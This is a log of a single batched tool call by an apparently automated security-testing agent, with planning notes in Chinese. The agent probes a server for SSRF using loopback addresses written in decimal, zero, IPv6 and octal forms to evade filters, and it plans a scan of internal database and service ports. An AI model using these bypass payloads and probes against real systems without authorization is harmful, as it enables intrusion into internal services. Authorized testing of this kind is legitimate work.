# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 批量测试基线对照与4个地址绕过形态，确认服务端是否真正发起HTTP请求

## Params

```json
{"@action":"tool_compose","human_readable_thought":"批量测试基线对照与4个地址绕过形态，确认服务端是否真正发起HTTP请求","identifier":"ssrf_port_bypass_batch1","next_movements":[{"content":"测试剩余端口 80,443,8080,6379,9200,3306,5432,27017,21,22","id":"port_probe_batch2","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"ctrl_closed\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST url=http://127.0.0.1:19999/ 对照组预期端口无服务\",\"depends_on\":[]},{\"call_id\":\"bypass_decimal\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST url=http://2130706433:5003/ 十进制编码回环地址测试是否被识别\",\"depends_on\":[]},{\"call_id\":\"bypass_zero\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST url=http://0:5003/ 零地址形式测试\",\"depends_on\":[]},{\"call_id\":\"bypass_ipv6\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST url=http://[::1]:5003/ IPv6回环地址测试\",\"depends_on\":[]},{\"call_id\":\"bypass_octal\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST url=http://0177.0.0.1:5003/ 八进制编码回环地址测试\",\"depends_on\":[]}]"}
```

